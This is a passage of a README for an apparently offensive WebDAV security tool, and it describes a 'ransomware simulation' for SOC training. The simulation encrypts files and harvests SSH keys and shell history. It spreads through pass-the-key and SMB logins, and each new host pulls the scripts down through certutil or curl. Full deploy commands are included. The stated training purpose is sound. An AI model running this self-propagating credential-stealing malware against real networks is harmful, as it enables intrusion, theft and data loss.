# Enhanced WebDAV Security Assessment Tool (EWT)

... (content remains the same up to the LureCraft section)

## LureCraft: Offensive Operations

... (content remains the same up to the Ransomware Simulation section)

### Ransomware Simulation (SOC Training)
**WARNING:** This is a non-destructive training tool. Only run it in a controlled environment where you have explicit permission.

This feature simulates a ransomware attack to test an organization's detection and response procedures. It uses a reversible cipher, spreads laterally, and displays a WannaCry-style TUI.

#### How it Works
1.  **Initial Deployment**: The operator uses the `deploy-ransomware` command to transfer the simulation scripts to an initial target.
2.  **Local Execution**: The propagation script starts on the target, "encrypting" files and launching the full-screen WannaCry TUI.
3.  **Data Collection & Propagation**:
    *   **On Linux**, the script initiates an advanced lateral movement sequence:
        1.  **Harvest**: It searches the local filesystem for SSH private keys (`id_rsa`, `id_dsa`), `known_hosts` files, SSH `config` files, and `.bash_history` to build a list of potential targets, users, and keys.
        2.  **Pass-the-Key Attack**: It then attempts to authenticate to the discovered hosts using the harvested keys.
    *   **On Windows**, the script scans the local /24 subnet for hosts with port 445 (SMB) open and attempts to authenticate using the credentials provided in `simulation_credentials.json`.
4.  **Chain Reaction**: If authentication is successful, the script deploys itself to the new host and the process repeats.
    *   **Windows-to-Windows/Linux**: Uses `certutil.exe` on the new target to download the simulation scripts from the operator's WebDAV server.
    *   **Linux-to-Windows/Linux**: Uses `curl` on the new target to download the scripts.

#### Simulation Credentials (for Windows)
For the simulation to spread to or from **Windows hosts**, it needs credentials.
*   A file named `simulation_credentials.json.example` is provided.
*   **You must copy this file to `simulation_credentials.json`** and populate it with usernames and passwords that are valid in your test environment.
*   The script will use these credentials to attempt authentication against discovered SMB services.

#### Usage
**1. Configure Credentials (for Windows propagation):**
Copy `simulation_credentials.json.example` to `simulation_credentials.json` and edit it.

**2. Start the WebDAV server (required for propagation):**
```bash
python ewt_cli.py serve
```

**3. Deploy the simulation:**
```bash
# Windows Target
python ewt_cli.py remote deploy-ransomware --os windows --target <TARGET_IP> --user <USER> --password <PASSWORD> --start-path "C:\\Users\\Public\\Documents" --webdav-url http://<YOUR_IP>:8080

# Linux Target
python ewt_cli.py remote deploy-ransomware --os linux --target <TARGET_IP> --user <USER> --key-file /path/to/id_rsa --start-path /home
```

**4. Decrypt and restore files:**
After the exercise, run the decryptor on each affected machine.
```bash
python decryptor.py /path/to/encrypted/directory
```

## Installation
... (rest of the file remains the same)
